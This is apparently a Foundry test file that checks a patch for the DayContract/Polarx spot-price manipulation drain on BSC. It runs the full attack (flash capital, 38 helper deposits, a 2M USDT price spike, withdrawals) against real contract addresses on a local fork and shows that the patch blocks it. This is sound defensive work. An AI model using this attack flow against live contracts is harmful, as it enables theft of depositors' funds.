// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {DayHelper} from "./2026-03-DayContract.sol";

// Patch verification for the DayContract / Polarx (Mar 2026) spot-manipulation drain.
//
// The fix (patch/fix.diff): DayContract.withdraw() keeps the USDT amount that
// vault.redeemLP() returns for the order's own LP and pays at most that much principal.
// An order minted at a manipulated spot price can no longer pull its full face value out
// of the vault's shared LP. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// The attack is the same 38-helper flow as test/DayContract_exp.sol (and the Playground's
// DayContractDrain.run()), run inline from the test contract with the flash-loan capital
// dealt to it: BSC's 55M block gas limit caps a single call, so the whole attack cannot run
// inside one exploit-contract call under forge. The helpers are the Playground's DayHelper.
//
// Run offline: _shared/run_poc.sh 2026-03-DayContract_exp --match-path test/DayContract_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IDay {
    function deposit(uint256 amount) external;
    function withdraw(uint256 orderId) external;
}

interface IReferralMin {
    function register(address referrer) external;
}

interface IRouterMin {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract DayContractPatchTest is Test {
    address constant DAY = 0x587984549f7E61C0ED8131B1F6614F592573a43C;
    address constant VAULT = 0x66426a835c71C20AC222C8441117f78Aa8f2FF12;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant PSTAR = 0xa0d94224E5434471638b82985aF61B79109E09f5;
    address constant PAIR = 0x3F7b54e8b46B8a0780628A2361dcd9C3873fA9D9;
    address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
    address constant REFERRAL = 0x50481E67dDc47c21Ab8d64f2350748b88646A615;
    address constant SPONSOR = 0xB08dFCE61875d282B2dc022ff471c2Da5d1bbF58;

    uint256 constant FORK_BLOCK = 89_610_263; // attack block - 1, as in DayContract_exp
    // MANIP_USDT + DEPOSIT_EACH * 38 + 50 ether, as in the PoC and the Playground setup
    uint256 constant CAPITAL = 2_038_050 ether;
    uint256 constant DEPOSIT = 1_000 ether;

    string constant PATCHED_RUNTIME = "patch/runtime/0x587984549f7e61c0ed8131b1f6614f592573a43c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(DAY, "DayContract");
        vm.label(VAULT, "SettlementVault");
        vm.label(PSTAR, "PSTAR");
        vm.label(PAIR, "PSTAR/USDT");
    }

    function _applyPatch() internal {
        vm.etch(DAY, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _vaultLP() internal view returns (uint256) {
        return IERC20Min(PAIR).balanceOf(VAULT);
    }

    function _vaultUSDT() internal view returns (uint256) {
        return IERC20Min(USDT).balanceOf(VAULT);
    }

    uint256 constant NUM_HELPERS = 38;
    uint256 constant MANIP_USDT = 2_000_000 ether;

    function _attack() internal returns (uint256 endBal) {
        deal(USDT, address(this), CAPITAL);
        IReferralMin(REFERRAL).register(SPONSOR);

        DayHelper[] memory helpers = new DayHelper[](NUM_HELPERS);
        for (uint256 i = 0; i < NUM_HELPERS; i++) {
            helpers[i] = new DayHelper(DAY, USDT, REFERRAL, SPONSOR);
            require(IERC20Min(USDT).transfer(address(helpers[i]), DEPOSIT), "fund helper");
        }

        // Two fair-price deposits.
        helpers[0].deposit(DEPOSIT);
        helpers[1].deposit(DEPOSIT);

        // Spike PSTAR with 2M USDT.
        IERC20Min(USDT).approve(ROUTER, type(uint256).max);
        address[] memory buyPath = new address[](2);
        buyPath[0] = USDT;
        buyPath[1] = PSTAR;
        IRouterMin(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            MANIP_USDT, 0, buyPath, address(this), block.timestamp
        );
        uint256 pstarBal = IERC20Min(PSTAR).balanceOf(address(this));

        // 36 deposits at the inflated spot.
        for (uint256 i = 2; i < NUM_HELPERS; i++) {
            helpers[i].deposit(DEPOSIT);
        }

        // Dump PSTAR back to USDT.
        IERC20Min(PSTAR).approve(ROUTER, type(uint256).max);
        address[] memory sellPath = new address[](2);
        sellPath[0] = PSTAR;
        sellPath[1] = USDT;
        IRouterMin(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            pstarBal, 0, sellPath, address(this), block.timestamp
        );

        // Withdraw every order and collect the USDT.
        for (uint256 i = 0; i < NUM_HELPERS; i++) {
            helpers[i].withdraw(0);
            helpers[i].sweep(USDT, address(this));
        }
        endBal = IERC20Min(USDT).balanceOf(address(this));
    }

    /// Control: on the original code the attack ends with ~10.6k USDT profit, paid out of
    /// the vault's shared LP.
    function test_vulnerable_exploitDrainsSharedLP() public {
        uint256 lpBefore = _vaultLP();
        uint256 endBal = _attack();
        emit log_named_decimal_uint("vulnerable: attacker profit (USDT)", endBal - CAPITAL, 18);
        emit log_named_decimal_uint("vulnerable: vault LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault LP after", _vaultLP(), 18);
        assertGt(endBal, CAPITAL + 1_000 ether, "vulnerable DayContract should pay the attacker");
        assertLt(_vaultLP(), lpBefore, "shared vault LP is liquidated to pay principals");
    }

    /// The patched contract: the same attack loses money and the vault's shared LP is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpBefore = _vaultLP();
        uint256 usdtBefore = _vaultUSDT();
        uint256 endBal = _attack();
        emit log_named_decimal_uint("patched: attacker loss (USDT)", CAPITAL - endBal, 18);
        emit log_named_decimal_uint("patched: vault LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched: vault LP after", _vaultLP(), 18);
        emit log_named_decimal_uint("patched: vault USDT before", usdtBefore, 18);
        emit log_named_decimal_uint("patched: vault USDT after", _vaultUSDT(), 18);
        assertLt(endBal, CAPITAL, "attacker must not profit");
        assertGe(_vaultLP(), lpBefore, "shared vault LP must not be liquidated");
        assertGe(_vaultUSDT(), usdtBefore, "vault USDT must not be drained");
    }

    function _newUser(string memory name) internal returns (address user) {
        user = makeAddr(name);
        vm.prank(user);
        IReferralMin(REFERRAL).register(SPONSOR);
        deal(USDT, user, DEPOSIT);
        vm.startPrank(user);
        IERC20Min(USDT).approve(DAY, DEPOSIT);
        IDay(DAY).deposit(DEPOSIT);
        vm.stopPrank();
    }

    /// Honest deposit and withdrawal with no price manipulation: the user gets back what the
    /// order's LP redeems for (her 1,000 USDT less the pool's swap costs) and the vault's
    /// shared LP is not touched.
    function test_patched_honestDepositWithdraw() public {
        _applyPatch();
        uint256 lpBefore = _vaultLP();
        address alice = _newUser("alice");
        assertEq(IERC20Min(USDT).balanceOf(alice), 0);

        vm.prank(alice);
        IDay(DAY).withdraw(0);
        uint256 got = IERC20Min(USDT).balanceOf(alice);
        emit log_named_decimal_uint("patched: alice deposited", DEPOSIT, 18);
        emit log_named_decimal_uint("patched: alice withdrew", got, 18);
        assertGt(got, (DEPOSIT * 98) / 100, "honest withdrawal returns ~the deposit");
        assertLe(got, DEPOSIT, "never more than the principal");
        assertGe(_vaultLP(), lpBefore, "shared LP untouched");
    }

    /// When the order's LP is worth more than its principal (PSTAR price rose after the
    /// deposit), the patched withdraw still pays exactly the full principal.
    function test_patched_fullPrincipalWhenLPCovers() public {
        _applyPatch();
        _newUser("carol");
        address bob = _newUser("bob");

        // An independent buyer lifts the PSTAR price after the deposits. (PSTAR only opens
        // trading once the vault's LP is worth its open threshold; at this block that takes
        // two deposits, the same as in the attack, where the 2M buy also follows two deposits.)
        address buyer = makeAddr("buyer");
        deal(USDT, buyer, 200_000 ether);
        vm.startPrank(buyer);
        IERC20Min(USDT).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = PSTAR;
        IRouterMin(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            200_000 ether, 0, path, buyer, block.timestamp
        );
        vm.stopPrank();

        uint256 vaultUsdtBefore = _vaultUSDT();
        vm.prank(bob);
        IDay(DAY).withdraw(0);
        emit log_named_decimal_uint("patched: bob withdrew", IERC20Min(USDT).balanceOf(bob), 18);
        emit log_named_decimal_uint("patched: vault kept from bob's LP", _vaultUSDT() - vaultUsdtBefore, 18);
        assertEq(IERC20Min(USDT).balanceOf(bob), DEPOSIT, "full principal paid");
    }
}
